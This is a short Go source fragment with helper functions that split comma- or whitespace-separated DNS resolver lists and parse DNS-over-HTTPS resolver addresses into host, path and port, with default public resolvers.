func parseResolverList(input string) []string {
	if strings.TrimSpace(input) == "" {
		input = "8.8.8.8,1.1.1.1,9.9.9.9"
	}
	return splitList(input, 16)
}

func parseDohResolverList(input string) []dohResolverInfo {
	items := splitList(input, 16)
	resolvers := make([]dohResolverInfo, 0, len(items))
	for _, item := range items {
		host, path, port := parseDohResolver(item)
		if host != "" {
			resolvers = append(resolvers, dohResolverInfo{Host: host, Path: path, Port: port})
		}
	}
	return resolvers
}

func splitList(input string, max int) []string {
	fields := strings.FieldsFunc(input, func(r rune) bool {
		return r == ',' || r == ';' || r == ' ' || r == '\t' || r == '\r' || r == '\n'
	})
	if len(fields) > max {
		fields = fields[:max]
	}
	return fields
}

func parseDohResolver(raw string) (string, string, uint16) {
	port := uint16(443)
	hostStart := raw
	if strings.HasPrefix(hostStart, "http") {
		hostStart = strings.TrimPrefix(hostStart, "https://")
		hostStart = strings.TrimPrefix(hostStart, "http://")
	}
	path := "/dns-query"
	hostPort := hostStart
	if slash := strings.IndexByte(hostStart, '/'); slash >= 0 {
		hostPort = hostStart[:slash]
		if hostStart[slash:] != "" {
			path = hostStart[slash:]
		}
	}
	host := hostPort
	if colon := strings.LastIndexByte(hostPort, ':'); colon >= 0 {
		host = hostPort[:colon]
		var parsed uint64
		for _, ch := range hostPort[colon+1:] {
			if ch < '0' || ch > '9' {
				parsed = 0
				break
			}
			parsed = parsed*10 + uint64(ch-'0')
		}
		if parsed > 0 && parsed <= 65535 {
			port = uint16(parsed)
		}
	}
	return host, path, port
}
